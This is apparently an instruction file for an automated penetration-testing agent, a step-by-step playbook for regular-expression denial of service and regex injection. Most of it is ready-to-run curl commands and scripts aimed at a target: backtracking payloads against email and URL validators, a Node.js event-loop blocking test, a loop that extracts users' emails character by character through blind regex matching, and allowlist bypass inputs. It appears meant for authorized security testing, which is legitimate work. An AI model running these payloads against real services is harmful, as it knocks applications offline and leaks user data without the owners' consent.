# Regular Expression DoS (ReDoS) / Regex Injection

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=redos&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Regular Expression Denial of Service (ReDoS) exploits catastrophic backtracking in regex
engines. When a regex with nested quantifiers or overlapping alternation processes a
specially crafted input, the matching time grows exponentially — a single request can
lock a CPU core for minutes or hours, causing application-level DoS.

Regex Injection occurs when user input is embedded into a regex pattern, allowing the
attacker to control the regex itself — leading to ReDoS, information disclosure via
blind regex matching, or logic bypass.

## When to Use

- Application uses regex for input validation (email, URL, phone number)
- Search/filter functionality accepts regex patterns
- User input is passed to regex match/test/exec functions
- Application is Node.js (single-threaded — ReDoS blocks the event loop)
- Error messages or docs mention regex-based validation

## Phase 1 — Detect Regex Processing

```bash
# Test if input is used as regex pattern
curl -s "$TARGET/api/search?q=test.*" | head -c 200
curl -s "$TARGET/api/search?q=test%5B" 2>&1  # [ without ] = invalid regex
# Error about invalid regex = user input used as regex pattern

# Test for regex special characters causing errors
curl -s "$TARGET/api/search?q=%28%28%28" -w "\n%{http_code}"  # (((
curl -s "$TARGET/api/search?q=%5B%5B%5B" -w "\n%{http_code}"  # [[[
curl -s "$TARGET/api/search?q=*" -w "\n%{http_code}"           # bare quantifier
# 500 error or regex error message = regex injection point
```

## Phase 2 — ReDoS via Catastrophic Backtracking

### Evil Regex Patterns (when you can inject the regex)
```bash
# Classic evil regex: (a+)+$ matched against "aaaaaaaaaaaaaaaaX"
# Exponential backtracking on non-matching input
curl -s "$TARGET/api/search?pattern=(a%2B)%2B%24&input=aaaaaaaaaaaaaaaaaaaaX" \
  --max-time 10 -w "\n%{time_total}"

# Other evil patterns:
# (a|aa)+$     — alternation overlap
# (a|a?)+$     — optional overlap
# (.*a){x}     — greedy + backreference (x > 10)
# ([a-zA-Z]+)*$ — character class with Kleene star wrapper
```

### ReDoS Against Known Vulnerable Validation Patterns
```bash
# Email validation ReDoS (many regex implementations are vulnerable)
# Common vulnerable pattern: ^([a-zA-Z0-9])(([\-.]|[_]+)?([a-zA-Z0-9]+))*(@)
PAYLOAD=$(python3 -c "print('a' * 50 + '!')")
curl -s "$TARGET/api/register" -d "email=$PAYLOAD" --max-time 15 -w "\nTime: %{time_total}s"

# URL validation ReDoS
PAYLOAD=$(python3 -c "print('http://' + 'a' * 50 + '!')")
curl -s "$TARGET/api/submit" -d "url=$PAYLOAD" --max-time 15 -w "\nTime: %{time_total}s"

# Compare timing: normal input vs evil input
NORMAL_TIME=$(curl -s "$TARGET/api/register" -d "email=test@test.com" -w "%{time_total}" -o /dev/null)
EVIL_TIME=$(curl -s "$TARGET/api/register" -d "email=$(python3 -c "print('a'*30+'!')")" --max-time 15 -w "%{time_total}" -o /dev/null)
echo "Normal: ${NORMAL_TIME}s | Evil: ${EVIL_TIME}s"
# 10x+ difference = ReDoS confirmed
```

## Phase 3 — Regex Injection Attacks

### Information Disclosure via Blind Regex
```bash
# If the app uses user-supplied regex to filter/search data:
# Extract data character by character using regex anchors

# Does any user's email start with 'a'?
curl -s "$TARGET/api/search?q=^a" -w "%{http_code}"
# 200 with results = yes; 200 with empty = no

# Extract email character by character
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z 0 1 2 3 4 5 6 7 8 9; do
  COUNT=$(curl -s "$TARGET/api/search?q=^admin@${c}" | jq 'length')
  [ "$COUNT" != "0" ] && echo "Match: $c"
done
```

### Logic Bypass via Regex Injection
```bash
# If regex validates input and you can inject:
# Inject .* to match anything
curl -s "$TARGET/api/validate?pattern=.*"

# Inject | for alternation (bypass allowlist)
curl -s "$TARGET/api/process?allowed=safe_value|evil_value"

# Null byte to terminate regex early (some languages)
curl -s "$TARGET/api/search?q=valid%00(.*)"
```

## Phase 4 — Language-Specific Payloads

### Node.js (highest impact — single-threaded event loop)
```bash
# Node.js regex blocks the ENTIRE event loop
# A single request can DoS the whole application
PAYLOAD=$(python3 -c "print('a' * 100 + 'X')")
curl -s "$TARGET/api/validate" -d "input=$PAYLOAD" --max-time 30 &
# While this runs, test if the application is unresponsive:
sleep 2
curl -s "$TARGET/health" --max-time 5 -w "%{http_code}"
# Timeout or no response = event loop blocked = confirmed ReDoS
```

### Python
```python
# Python re module is vulnerable to backtracking
# re2 (Google's RE2) is immune
import re, time
pattern = r'^(a+)+$'
evil = 'a' * 30 + 'X'
start = time.time()
re.match(pattern, evil)
print(f"Time: {time.time() - start}s")
```

### Java
```bash
# Java's Pattern class is vulnerable to backtracking
# java.util.regex uses NFA by default
# Same evil patterns apply
```

## Phase 5 — Validation

```bash
# Timing-based confirmation through recording proxy
# Step 1: Baseline timing
BASELINE=$(curl -s "$TARGET/api/register" \
  -d "email=normal@test.com" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "%{time_total}" -o /dev/null)

# Step 2: Evil input timing
EVIL=$(curl -s "$TARGET/api/register" \
  -d "email=$(python3 -c "print('a'*25+'!')")" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  --max-time 30 \
  -w "%{time_total}" -o /dev/null)

echo "Baseline: ${BASELINE}s | Evil: ${EVIL}s"
# Exponential growth with input length = ReDoS

# Step 3: Verify exponential growth (increase payload length)
for len in 15 20 25 30; do
  T=$(curl -s "$TARGET/api/register" \
    -d "email=$(python3 -c "print('a'*$len+'!')")" \
    --max-time 30 -w "%{time_total}" -o /dev/null)
  echo "Length $len: ${T}s"
done
# Each +5 chars should roughly double the time
```

## Severity Classification

| Finding | Severity |
|---|---|
| ReDoS on Node.js app (blocks event loop, full application DoS) | High |
| ReDoS on multi-threaded app (blocks one worker/thread) | Medium |
| ReDoS requiring very long input (>1000 chars) | Low |
| Regex injection → blind data extraction | High |
| Regex injection → validation bypass | Medium–High |
| Regex error messages disclosing internal patterns | Low |

## References

- PayloadsAllTheThings: Regular Expression
- OWASP: Regular Expression Denial of Service (ReDoS)
- Snyk: ReDoS research and safe-regex tool
- James Davis et al.: "The Impact of Regular Expression Denial of Service" (IEEE S&P 2018)

## Handoff

After confirming ReDoS/regex injection:
- If full application DoS → document availability impact
- If blind data extraction → chain with `information-disclosure`
- If validation bypass → chain to underlying vuln class
- Run `triage-validation` on the finding
